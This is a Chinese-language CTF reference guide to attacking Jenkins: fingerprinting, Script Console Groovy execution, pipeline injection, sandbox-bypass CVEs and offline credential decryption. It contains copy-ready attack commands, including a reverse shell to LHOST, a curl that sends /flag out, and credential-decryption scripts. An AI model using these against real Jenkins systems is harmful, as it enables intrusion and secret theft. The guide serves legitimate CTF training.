---
title: "CTF Web - Jenkins Pipeline 与 Groovy 沙箱"
categories: ["web"]
topics:
  - "Jenkins 端点指纹与版本/权限判读"
  - "Script Console 三入口与 Groovy 命令执行"
  - "Pipeline 语法、CpsFlowExecution 与 Jenkinsfile 注入"
  - "Groovy Sandbox、Script Security 白名单与历史绕过"
  - "凭据存储链：master.key → hudson.util.Secret → credentials.xml"
signals:
  - "响应头出现 X-Jenkins: 2.401.3 与 X-Jenkins-Session"
  - "8080 端口 /api/json 返回 hudson.model.Hudson 的 jobs 列表"
  - "/script 返回含 textarea name=\"script\" 的 Groovy 控制台"
  - "403 body 含 No valid crumb in request，或缺少 Jenkins-Crumb"
  - "Set-Cookie: JSESSIONID.<hash>=... 形态的会话 Cookie"
  - "/securityRealm/user/admin/descriptorByName/ 路径返回 200"
  - "/jnlpJars/jenkins-cli.jar 可下载，且 /crumbIssuer/api/json 可访问"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Web - Jenkins Pipeline 与 Groovy 沙箱

> **适用版本**：Jenkins 2.7x–2.5xx 与 LTS 2.4xx（Script Console 三入口、crumb 机制、Pipeline 两套语法自 2.x 起稳定）；CVE-2024-23897 影响 ≤2.441 与 LTS ≤2.426.2
> **最后更新**：2026-12-13
> **覆盖**：端点指纹、Script Console、Jenkinsfile 注入、沙箱绕过、凭据解密、agent 跳板
> **参考**：Jenkins 官方文档（Pipeline/Script Console）、Jenkins 安全公告、NVD、Script Security 插件仓库、vulhub

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 判读：看到这些特征就锁定 Jenkins

- 看到 `X-Jenkins: 2.401.3` 响应头（连 404 页面也带），说明就是 Jenkins 本体，且版本号直接可读，不必翻页面找 `Jenkins ver.`。
- 看到 `X-Jenkins-Session: 1a2b3c4d` 与 `Set-Cookie: JSESSIONID.<hash>=...`，说明 Jenkins 用自己的 Servlet 会话，`JSESSIONID` 后缀 hash 是 2.x 的固定格式。
- 看到 `X-Instance-Identity: <base64>`，说明实例身份公钥暴露，可用于比对镜像/靶场指纹，也能确认"这确实是 Jenkins"而非 Jenkins X 仿站。
- 看到 `X-Required-Permission: hudson.model.Hudson.Read`，说明请求被权限系统拦下但已进入 Jenkins，这个头比 403 页面本身信息量更大。
- 看到 401 且 `WWW-Authenticate: Basic realm="Jenkins Security Realm"`，说明对匿名关闭了读权限，但通常 `/login` 与 `/jnlpJars/` 仍可能匿名可达。
- 看到 `/api/json` 返回 `{"_class":"hudson.model.Hudson","jobs":[{"name":...,"_class":"hudson.model.FreeStyleProject"}]}`，说明匿名可读，任务名、颜色、`lastBuild` 全在里面，直接给你攻击面清单。
- 看到 `/script` 页面里有 `<textarea name="script">` 与 `Groovy script` 标题，说明 Script Console 对当前身份开放，等于已经拿到 Jenkins 主进程的 Groovy 执行权。
- 看到 `/crumbIssuer/api/json` 返回 `{"crumb":"...","crumbRequestField":"Jenkins-Crumb"}`，说明 CSRF 防护开启，所有 POST 必须带对应头或 `?crumb=`。
- 看到 403 且 body 含 `No valid crumb in request`，说明请求参数没问题，只是缺 crumb，不算认证失败。
- 看到 `/securityRealm/user/admin/descriptorByName/...` 这类带 `descriptorByName` 的路径，说明是 Stapler 路由，历史上这里是未认证 RCE 的入口（CVE-2018-1000861）。
- 看到 `/jnlpJars/jenkins-cli.jar` 能下载，说明 CLI 面存在；配合 `java -jar jenkins-cli.jar -s ...` 可打 CVE-2024-23897 的任意文件读取。
- 看到 `/computer/(built-in)/` 或 `/computer/<node>/script` 可访问，说明能看到 agent 列表，内置节点上的 Script Console 同样能执行代码。

- 看到 `/job/<name>/config.xml` 返回 200，说明任务配置可读，SCM 地址、`<credentialsId>`、内联 `<script>` 全在里面。
- 看到 `/job/<name>/build?delay=0sec` 这类可直接触发的形状，说明匿名有 Build 权限，参数化构建是首选注入面。
- 看到 `/descriptorByName/` 下返回 `{"_class":"...StringParameterDefinition"}` 的 JSON，说明该 Stapler 路由可用于探测插件与版本。

### 决策：从信号到下一步

- 匿名 `/api/json` 可读 → 先枚举 job 与构建历史，找"开发/部署/发布"类任务，那里才有凭据与部署目标。
- `/script` 200 → 直接 Groovy 执行并读 `/flag`、`/var/jenkins_home/credentials.xml`，不要在 Jenkinsfile 上绕。
- `/script` 403 但能读 job → 看 job 是否允许匿名触发或参数化构建，用参数注入 / Pipeline 注入换执行权。
- 有 job 配置权限（`Job/Configure`）→ 改 Jenkinsfile 或流水线脚本为 `sh 'id'`，比找沙箱绕过稳。
- 只有 `Job/Read` → 优先看构建日志与 `consoleText`，token、密码、内网地址常年裸奔在日志里。
- Groovy 被沙箱拦（`RejectedAccessException`）→ 先判断是 Sandbox 还是 Script Security 审批，再决定用已批准步骤、`@NonCPS` 还是历史 CVE。
- 拿到低权 shell 在 agent 上 → 立刻看该 agent 能连什么（构建节点常在内网核心），以及能否反向读 master 的 `secrets/`。

- 能读 `/job/x/config.xml` 却无写权限 → 从 `<scm>` 与 `<credentialsId>` 反查凭据 id，再用任何能绑定该 id 的步骤读取。
- 有 `Overall/Read` 但 `Job/Read` 403 → 用 `/api/json?tree=jobs[name]`、`/view/all/`、`/computer/api/json` 交叉验证，别因一个 403 就放弃任务枚举。

### 补测清单（按序执行，命中即止）

1. `curl -s -D- http://T:8080/api/json -o /dev/null | grep -i '^x-jenkins'`，先定版本。
2. `curl -s -o /dev/null -w '%{http_code}\n' http://T:8080/script`，判 Script Console 是否对匿名开放。
3. `curl -s http://T:8080/crumbIssuer/api/json`，拿 crumb 字段名与值。
4. `curl -s http://T:8080/api/json?tree=jobs[name,url,color]`，列任务与最近构建状态。
5. `curl -s http://T:8080/job/<name>/lastBuild/consoleText | tail -50`，看日志泄露。
6. `curl -s -o /dev/null -w '%{http_code}\n' http://T:8080/jnlpJars/jenkins-cli.jar`，判 CLI 面。

## 核心知识点

### 1. 端点、版本与匿名权限面

- 版本读取优先级：`X-Jenkins` 头 > `/api/json` 的 `_class` 行为差异 > `/login` 页面里的 `Jenkins ver. x.y`。
- 关键端点：`/api/json`、`/script`、`/manage`、`/manage/script`、`/computer/`、`/crumbIssuer/api/json`、`/jnlpJars/jenkins-cli.jar`、`/whoAmI/api/json`、`/securityRealm/`。
- 匿名读由 `AuthorizationStrategy` 决定；`hudson.security.AuthorizationStrategy$Unsecured` 时任何人都能建 job（等于 RCE）。
- 新版 `/manage` 在无权限时 302 到 `/login?from=%2Fmanage`，可用来区分"无权限"与"路由不存在"。
- API 支持 `tree=` 投影：`/api/json?tree=jobs[name,lastBuild[number,result],scm[url]]`，一次拿全量信息。
- `/job/<name>/config.xml` 可读时直接暴露 SCM 地址、凭据 ID、构建触发器——这是最高价值的一个文件。
- Jenkins 的 404 页面也带 `X-Jenkins` 与 `X-Jenkins-Session`，所以"404"不等于"没装 Jenkins"。
- 反代前缀（如 `/jenkins/`）会改变所有路径，但 `X-Jenkins` 头不受影响——用头判本体，用路径做请求。
- 常见部署：`/var/jenkins_home`（容器与 deb 通用），war 部署在 tomcat 下则路径带 `/jenkins`。

### 2. Script Console：三个入口与 Groovy 执行

- 入口一 `/script`：全局 Groovy 控制台，需要 `Overall/Administer` 或 `Overall/SystemRead`（版本相关），执行在 master JVM 内。
- 入口二 `/manage/script`：同一控制台的别名路由，权限判断一致，某些反代只拦了 `/script` 而漏了它。
- 入口三 `/computer/<node>/script`：在指定 agent 上执行，权限是 `Agent/<name>/Configure` 或管理员；内置节点 `(built-in)` 等于 master。
- 最小验证：`println "id".execute().text`；注意 `execute()` 返回 `Process`，不取 `.text` 什么都看不到。
- 读文件：`println new File('/flag').text`；列目录：`println new File('/').list().join('\n')`。
- 执行任意命令：`["/bin/sh","-c","cat /flag"].execute().text`，容器里没有 bash 时这是保底写法。
- 取环境变量：`System.getenv().each{ k,v -> println "$k=$v" }`，`ELASTICSEARCH_*`、`AWS_*` 常在这里。
- 直接调 Jenkins API：`Jenkins.instance.getRootUrl()`、`Jenkins.instance.getItems().each{ println it.name }`。
- 反弹 shell 用 `exec` 数组形式避免 Groovy 字符串转义地狱：`["/bin/sh","-c","bash -i >& /dev/tcp/LHOST/4444 0>&1"].execute()`。
- 注意执行是同步的：反弹 shell 会卡住请求，`Process` 不 detach 时页面超时，命令却已经执行了。

### 3. Pipeline：声明式与脚本式、CpsFlowExecution

- 脚本式（Scripted）以 `node { ... }` 开头，是纯 Groovy，能做循环与条件；声明式（Declarative）以 `pipeline { agent any stages { stage('x') { steps { ... } } } }` 为骨架，结构固定、校验更严。
- 声明式里任何逻辑必须放进 `script { }` 块，否则语法错误——注入时记住这一点。
- Jenkinsfile 来源三种：SCM（`Jenkinsfile` 在仓库根）、Job 内联（`config.xml` 里的 `<script>`）、共享库 `vars/`。
- CPS 转换把流水线状态持久化到 `/var/jenkins_home/jobs/<job>/builds/<n>/program.dat`，重启后从断点续跑；这个文件的反序列化历史上是 RCE 面。
- `@NonCPS` 让方法逃逸 CPS 转换，可以返回不可序列化对象，但**不**逃逸沙箱——这一点常被误解。
- 并行/`parallel`、`input` 步骤、`timeout` 会改变执行流，注入时优先选 `steps` 里必然执行的第一步。
- `environment { }` 里的值会进 shell 环境，但 Groovy 插值 `"${env.X}"` 与 shell 变量 `$X` 是两层，注入点不同。
- Pipeline 的 `sh` 步骤默认用 `sh -xe`，脚本内容原样落到临时文件执行，所以字符串拼接就是命令注入。

### 4. Groovy Sandbox 与 Script Security

- Pipeline 默认开沙箱，`sh`、`echo`、`readFile` 等 step 在白名单里，`java.lang.Runtime`、`File`、`"".execute()` 默认被拒。
- 拒绝时抛 `org.jenkinsci.plugins.scriptsecurity.sandbox.RejectedAccessException`，错误页会给出待审批的方法签名——这本身就是信息泄露。
- 审批记录在 `/scriptApproval/`，管理员可批量放行；CTF 里若该页可读，看看历史放行了什么（往往是出题人埋的捷径）。
- `@NonCPS` 不绕过沙箱；真正的绕过是历史 CVE：Script Security 插件在 1.5x 之前对 `GroovyShell`、`MethodClosure`、`@Grab` 等构造拦截不全。
- CVE-2019-1003000 系列就是沙箱绕过（影响 Script Security 与 Pipeline 组合的多个版本），利用点通常是未被拦截的元编程构造。
- 声明式流水线还多一层 `Declarative Pipeline` 校验，但 `script {}` 内仍然走同一沙箱。
- 若目标允许 `load` 共享库，且库路径可控，等于绕过沙箱直接跑 Groovy 类——优先检查 `@Library` 与 `library` 步骤的来源。
- 判断沙箱是否开启：在 `script {}` 里跑 `"id".execute().text`，报 `RejectedAccessException` 即开启，报 `Scripts not permitted to use method` 是审批问题。

### 5. 凭据存储链与解密

- 位置：`/var/jenkins_home/credentials.xml`（系统级）、`/var/jenkins_home/jobs/<job>/config.xml`（任务级）、`/var/jenkins_home/secrets/`。
- 加密链：`secrets/master.key` 解 `secrets/hudson.util.Secret`，后者再解 `credentials.xml` 里 `{AQAAABAAAA...}` 形态的密文。
- 这是 `hudson.util.Secret` 的 AES 体系，不同大版本的模式细节（ECB/CBC、IV 前缀）略有差异，脚本要能兜住两种。
- 解密后还要看凭据插件类型：`UsernamePassword`、`SSH Username with private key`、`Secret text`、`Secret file`。
- 更快的路：`withCredentials` 绑定的变量在构建进程环境里是明文，若能在流水线里执行，直接 `System.getenv()` 或 `sh 'env'` 打印。
- 凭据的 `id` 在 `config.xml` 里可见，配合 `binding`/`environment` 步骤可直接把 secret 注入到可控命令。
- `hudson.util.Secret` 泄露 + `credentials.xml` 泄露 = 全部凭据离线可取，不需要在 Jenkins 上执行代码。
- 云场景：`aws-credentials` 插件把 AK/SK 也存在这里，解出来直接打 S3/EC2。

```groovy
// /script 里的最小信息收集（Groovy）
println "whoami: " + "id".execute().text
println new File('/var/jenkins_home/config.xml').text.take(2000)
println new File('/var/jenkins_home/secrets/master.key').bytes.encodeHex()
println Jenkins.instance.getItems().collect { it.name + " -> " + it.getLastBuild()?.result }
```

### 6. 构建触发面与注入

- 触发方式：`/job/<name>/build`（POST）、`/buildWithParameters?k=v`、`/build?token=<token>`、`polling`、webhook（GitHub/GitLab 插件）。
- 参数化构建把用户输入塞进 `params`，流水线里 `sh "echo ${params.CMD}"` 是 Groovy 插值 → 直接命令注入，比沙箱绕过简单得多。
- 对比：`sh 'echo $CMD'` 是 shell 变量展开，`sh "echo ${params.CMD}"` 是 Groovy 先拼字符串——后者才是注入点。
- SCM 注入：若 job 从 fork 的 PR 构建（`githubPullRequest` 触发器），PR 内容就是 Jenkinsfile，等于任意代码执行。
- 共享库注入：`@Library('x@main')` 从 SCM 拉代码，改库即改所有引用它的流水线。
- `input`/`userInput` 步骤的提交值同样会进 shell，别只看 `params`。
- 构建日志 `/job/<name>/<n>/consoleText` 无认证可读时，泄露的是 `env` 全量与凭据回显，优先级高于 RCE。

```groovy
// 参数化构建里的两种写法：只有第一种会执行命令
sh "echo ${params.CMD}"      // Groovy 先插值 → 注入（CMD=; id; #）
sh 'echo $CMD'               // shell 变量展开 → 安全
// 声明式里放进 script 块：
script { sh "curl -d @/flag http://LHOST/" }
```

### 7. 部署形态与节点拓扑

- 传统 war 部署：`/usr/share/tomcat/webapps/jenkins.war`，`JENKINS_HOME` 由环境变量指定，路径常带 `/jenkins` 前缀。
- 官方 Docker 镜像：`/var/jenkins_home` 是卷，进程以 `jenkins`（uid 1000）运行，入口是 `/usr/local/bin/jenkins.sh`。
- 主从拓扑：`/computer/` 列表，`50000` 是 JNLP 端口，`/computer/<node>/config.xml` 里有 `remoteFS` 与标签。
- Inbound agent 的 `secret` 存在 `nodes/<name>/config.xml`，拿到后可伪造 agent 连 master，绕过前端鉴权。
- Kubernetes 插件用 pod 模板动态起 agent，模板里的 `hostPath`/`privileged` 直接决定容器逃逸面。
- 共享库缓存在 `$JENKINS_HOME/workflow-libs/`，改缓存即改所有引用该库的流水线。
- 反代下 `X-Forwarded-Proto`/`X-Forwarded-Host` 影响 `Jenkins.getRootUrl()`，反弹命令里的 URL 要用真实前缀。
- `jenkins.xml`/systemd unit 里的 `JAVA_ARGS` 常含 `-D` 系统属性与内存参数，有时泄露额外路径与调试开关。
- 判据：`/systemInfo` 200 时直接给出 `JENKINS_HOME`、Java 版本、系统属性与已装插件清单，等于白送环境情报。

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 匿名可读 `/api/json` | 200 且含 `jobs` | 枚举 job → 找 config.xml 与凭据 id |
| `/script` 200 | 页面含 `textarea name="script"` | 直接 Groovy 读 flag/credentials |
| `/script` 403 有 crumb 错误 | body 含 `No valid crumb` | 补 `Jenkins-Crumb` 头再打 |
| 有 Job/Configure | `/job/x/configure` 200 | 改流水线为 `sh 'id'` |
| 沙箱拦住 `execute()` | `RejectedAccessException` | 走参数注入、共享库或历史 CVE |
| 拿到 master filesystem | `secrets/master.key` 可读 | 离线解 `credentials.xml` |

## 攻击链与解题流程

### Step 1 指纹与版本定位

**目的**：确认 Jenkins 本体、版本区间与可用入口，避免在登录页空转。
**命令**：`curl -s -D- http://T:8080/ -o /dev/null | grep -iE '^(x-jenkins|x-jenkins-session|x-instance-identity)'`；再 `curl -s http://T:8080/api/json?tree=jobs[name,color]`
**失败分支**：8080 不通就扫 `8000,8081,8888,50000`（agent 端口）与 `/jenkins` 前缀；`X-Jenkins` 缺失但页面有 Jenkins 字样，多半是反代剥离了头，改用 `/crumbIssuer/api/json` 是否存在判断。

### Step 2 权限面测绘

**目的**：分清匿名、普通用户、管理员三种身份各自能碰什么。
**命令**：`for p in api/json script manage computer/ crumbIssuer/api/json jnlpJars/jenkins-cli.jar; do printf '%s ' $p; curl -s -o /dev/null -w '%{http_code}\n' "http://T:8080/$p"; done`
**失败分支**：全部 403/302 时说明匿名被彻底关闭，转 CVE-2024-23897 的 CLI 任意文件读（`java -jar jenkins-cli.jar -s http://T:8080/ -http connect-node @/var/jenkins_home/secrets/master.key`），或找登录页的弱口令 `admin:admin`/`jenkins:jenkins`。

### Step 3 取得执行权

**目的**：把读权限升级成"能跑命令"或"能改流水线"。
**命令**：`curl -s -c /tmp/j -b /tmp/j -H "Jenkins-Crumb: $(curl -s -c /tmp/j -b /tmp/j http://T:8080/crumbIssuer/api/json | jq -r .crumb)" --data-urlencode "script=println 'id'.execute().text" http://T:8080/script`
**失败分支**：`/script` 被拒就看 job 配置权；能改 Jenkinsfile 就写 `sh 'cat /flag'`；只能触发就用 `buildWithParameters` 把 payload 塞进参数；都失败则退回 CVE-2018-1000861 的 `descriptorByName/.../checkScriptCompile` 未认证编译执行。

### Step 4 沙箱绕过与凭据收割

**目的**：在沙箱开启时依然拿到代码执行，并把凭据换成可用身份。
**命令**：`curl -s ... --data-urlencode "script=println new File('/var/jenkins_home/credentials.xml').text"`，随后离线解密；或 `sh 'env | sort'`（若 step 可用）。
**失败分支**：`RejectedAccessException` 时改用白名单内的 `readFile`/`writeFile`/`sh` 组合，把逻辑压进 shell 脚本；`sh` 也被禁则看共享库 `@Library` 与 `pipeline-syntax`；仍不行就用 `@NonCPS` 方法包装反射调用（仅对"审批缺失"有效，不解决沙箱）。

### Step 5 横向与落地

**目的**：从 Jenkins 跳到 agent、内网或云，找真正的 flag 位置。
**命令**：`curl -s http://T:8080/computer/api/json | jq -r '.computer[].displayName'`；拿到 agent 后在 `/script` 里 `println new File('/var/jenkins_home/nodes/<name>/config.xml').text`
**失败分支**：agent 不可达就利用 `sshPublisher`/`Publish over SSH` 的已存凭据直接连；容器内无外网时读 `http://169.254.169.254/latest/meta-data/`；K8s 插件场景看 pod 模板的 `hostPath` 挂载，通常直接映射宿主机根目录。

## 常见变体与绕过

- **无 crumb 的 CSRF 绕过**：部分版本 GET 型变更接口（如 `/job/x/doDelete`）不校验 crumb；判据是无 crumb 的 POST 返回 200 而非 403。
- **`/scriptText` 直传**：`POST /scriptText` 只收 `script` 字段、不回显页面，适合盲打；判据是返回 `text/plain` 且命令已执行。
- **Stapler 未认证 RCE（CVE-2018-1000861）**：`descriptorByName/.../checkScriptCompile` 编译即执行；判据是 POST `value` 后命令生效而响应是编译错误 JSON。
- **CLI 任意文件读（CVE-2024-23897）**：args4j 的 `@file` 展开把文件内容带进错误信息；判据是 `connect-node @/etc/passwd` 的报错里出现 `root:x:0:0`。
- **Pipeline 参数注入**：`sh "echo ${params.CMD}"` 的 Groovy 插值；判据是把参数换成 `;id;` 后构建日志出现 uid。
- **共享库投毒**：`@Library('lib@master')` 指向可控仓库；判据是改库后所有引用它的 job 都执行了新代码。
- **SCM 的 PR 构建**：`githubPullRequest` 触发器对 fork 也构建；判据是 PR 里改 Jenkinsfile 后构建日志出现 payload 输出。
- **agent → master 反向读**：`/computer/(built-in)/script` 若权限判定有误，低权用户可在 master 执行；判据是节点页出现 Script Console 而全局 `/script` 403。
- **`config.xml` 上传替换**：有 `Job/Create` 时可上传带 `<script>` 的 config 直接定义流水线；判据是新建 job 后立即执行。
- **XStream 反序列化（CVE-2019-1003030）**：CLI/HTTP 的 XML 接口反序列化未过滤；判据是发送特制 XML 后进程外联或崩溃。
- **`program.dat` 反序列化**：CPS 持久化文件被替换后恢复执行；判据是重启后 job 执行异常代码。
- **匿名 `consoleText` 泄露**：构建日志未鉴权；判据是 `lastBuild/consoleText` 200 且含 `password=`。
- **`pipeline-syntax` 泄露**：`/job/x/pipeline-syntax/` 可生成步骤代码并回显 `descriptor` 字段；判据是匿名 200 且能生成 `withCredentials` 片段。
- **crumb 复用**：同一会话的 crumb 可反复使用，部分版本跨会话仍有效；判据是换 cookie 后旧 crumb 返回 200。
- **`quietPeriod` 绕过**：`?delay=0sec` 跳过静默期立即构建；判据是请求后立刻出现构建记录。

## 工具与脚本模板

- `curl`：所有请求的底座，重点在 `-D-` 看头、`--data-urlencode` 保 payload 不破、`-c/-b` 维持会话。
- `java -jar jenkins-cli.jar -s http://T:8080/`：CLI 面，`who-am-i`、`list-jobs`、`connect-node`，配合 `@file` 打 CVE-2024-23897。
- `jq`：解 `/api/json` 与 `computer/api/json`，`-r '.jobs[].name'` 直接出任务名。
- `nmap -p8080,50000 --script http-title`：区分 Jenkins 与同端口其它 Java 应用。
- `nuclei -t http/cves/2024/CVE-2024-23897.yaml`：模板化确认文件读。
- Metasploit：`search jenkins` 有多个模块，注意 `TARGETURI` 要按反代前缀改。
- vulhub：`jenkins/CVE-2018-1000861` 与 `jenkins/CVE-2024-23897` 可直接起靶场。
- `openssl enc -d -aes-128-ecb -K <master.key 前 16 字节>`：解 `hudson.util.Secret` 的第一层。
- `xxd -p -l16`：取 master.key 前 16 字节，避免手抄错。
- `groovy` / `groovysh`：本地验证 payload 语法，省得在靶机上试错。
- `hashcat`：把解出的 `{AQAA...}` 当密文做字典（仅在密码型凭据上有意义）。
- `Burp Suite`：改 crumb 头、改 `tree=` 投影、重放 `/script`。

```bash
# crumb 会话 + 一次 Groovy 执行（可复制）
J=http://T:8080 ; S=/tmp/jenkins.cookie
CRUMB=$(curl -s -c $S -b $S $J/crumbIssuer/api/json | jq -r .crumb)
curl -s -b $S -H "Jenkins-Crumb: $CRUMB" \
     --data-urlencode 'script=println "id".execute().text' $J/script
```

```bash
# 凭据离线解密模板（字段布局以实例为准，先 xxd 确认长度）
xxd -p -l 16 /var/jenkins_home/secrets/master.key          # 第一层 key
openssl enc -d -aes-128-ecb -K "$(xxd -p -l 16 /var/jenkins_home/secrets/master.key)" \
        -in /var/jenkins_home/secrets/hudson.util.Secret -out /tmp/secret.bin
# credentials.xml 里取 {AQAA...} 段，base64 解码后前 16 字节是 IV
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| POST `/script` 返回 403 `No valid crumb` | 缺 CSRF 头，不是权限不足 | 先 `GET /crumbIssuer/api/json`，再带 `Jenkins-Crumb` |
| `println "id".execute()` 无输出 | 只创建了 `Process` 没读流 | 加 `.text` 或 `.in.text`，必要时 `.waitFor()` |
| 沙箱报 `RejectedAccessException` | Pipeline 沙箱默认拦截反射与进程 | 换 `sh` 步骤、参数注入或已批准的 step |
| 页面 302 到 `/login?from=` | 匿名无权限，但路由存在 | 用 `X-Required-Permission` 确认权限名，改走 CLI/文件读 |
| 反代下所有路径 404 | 前缀 `/jenkins` 未加 | 用 `X-Jenkins` 头判本体，路径统一补前缀 |
| 解出的 secret 是乱码 | master.key 取错字节序/长度 | `xxd -p -l16` 取前 16 字节，模式按实例试 ECB/CBC |
| 反弹 shell 无回显 | 容器无 bash、master 出网被封 | `sh -c`、`/dev/tcp`、或把结果写 `consoleText` 可见处 |

- 验证：`curl -s -D- .../api/json` 的 `X-Jenkins` 版本与 `/whoAmI/api/json` 的行为一致，才算版本确认。
- 验证：`--data-urlencode` 提交的 Groovy 返回体里出现 `uid=` 真实回显，才算代码执行；仅 200 不算。
- 验证：`credentials.xml` 解密出的用户名能在目标上用 `-u user:pass` 成功访问一次，才算凭据有效。
- 验证：`/computer/api/json` 列出的节点名与 `nodes/<name>/config.xml` 对得上，才算 agent 面测绘完成。
- 验证：用 `lastBuild/consoleText` 里泄露的 token 能打通下一个服务，才算泄露有价值。
- 验证：沙箱旁路后同一 payload 在两次构建里都成功，才算稳定（一次成功可能是缓存/审批残留）。

## 进阶方向

- 验证 `program.dat` 反序列化：在本地 2.4xx 靶场替换该文件并触发恢复，观察 `CpsFlowExecution` 的恢复路径是否有类型校验。
- 共享库路径注入：构造 `library` 步骤的 `retriever` 指向本地目录，实证是否需要 `Trusted` 权限。
- Declarative 的 `agent { kubernetes { yaml '...' } }`：验证 pod 模板里的 `hostPath` 能否挂到宿主机 `/`，这是容器化 Jenkins 的常见提权点。
- Script Security 审批库的持久化：`/scriptApproval/` 的批准记录落在 `$JENKINS_HOME/scriptApproval.xml`，验证写该文件能否伪造批准。
- 凭据插件差异：`ssh-agent` 步骤下私钥进内存而非环境变量，验证从 `/proc/<pid>/mem` 或 agent socket 取用的可行性。
- 与 GitLab/GitHub 的 webhook 结合：伪造 `X-Gitlab-Token` 触发构建，验证 token 是否真被校验。
- 检测侧：`$JENKINS_HOME/logs/` 与 audit trail 插件记录谁在何时执行了 `/script`，可用作"日志找攻击链"的题面。

- 验证 `nodes/<name>/config.xml` 里的 agent secret 能否直接用于 JNLP 连接（`java -jar agent.jar -jnlpUrl ...`），判断免密跳板是否成立。
- 验证 `scriptApproval.xml` 写入后是否无需重启即生效，确认审批库的加载时机。
- 验证替换 `workflow-libs` 缓存后是否影响已存在的 job，确认共享库的信任边界。
- 验证 `X-Forwarded-Host` 污染能否让 `Jenkins.getRootUrl()` 指向攻击者域名，从而劫持重置密码邮件。
- 验证 `config.xml` 里 `<script>` 内联流水线的沙箱状态与普通 Jenkinsfile 是否一致。

## 参考来源

- Jenkins 官方文档：使用 Script Console：https://www.jenkins.io/doc/book/managing/script-console/ （访问于 2026-12-13）
- Jenkins 官方文档：Pipeline 语法：https://www.jenkins.io/doc/book/pipeline/syntax/ （访问于 2026-12-13）
- Jenkins 官方文档：Pipeline 步骤参考：https://www.jenkins.io/doc/pipeline/steps/ （访问于 2026-12-13）
- Jenkins 官方文档：使用凭据：https://www.jenkins.io/doc/book/using/using-credentials/ （访问于 2026-12-13）
- Jenkins 安全公告列表：https://www.jenkins.io/security/advisories/ （访问于 2026-12-13）
- NVD：CVE-2024-23897（CLI 任意文件读取）：https://nvd.nist.gov/vuln/detail/CVE-2024-23897 （访问于 2026-12-13）
- NVD：CVE-2018-1000861（Stapler 未认证 RCE）：https://nvd.nist.gov/vuln/detail/CVE-2018-1000861 （访问于 2026-12-13）
- Script Security 插件仓库：https://github.com/jenkinsci/script-security-plugin （访问于 2026-12-13）
- vulhub 靶场仓库：https://github.com/vulhub/vulhub （访问于 2026-12-13）
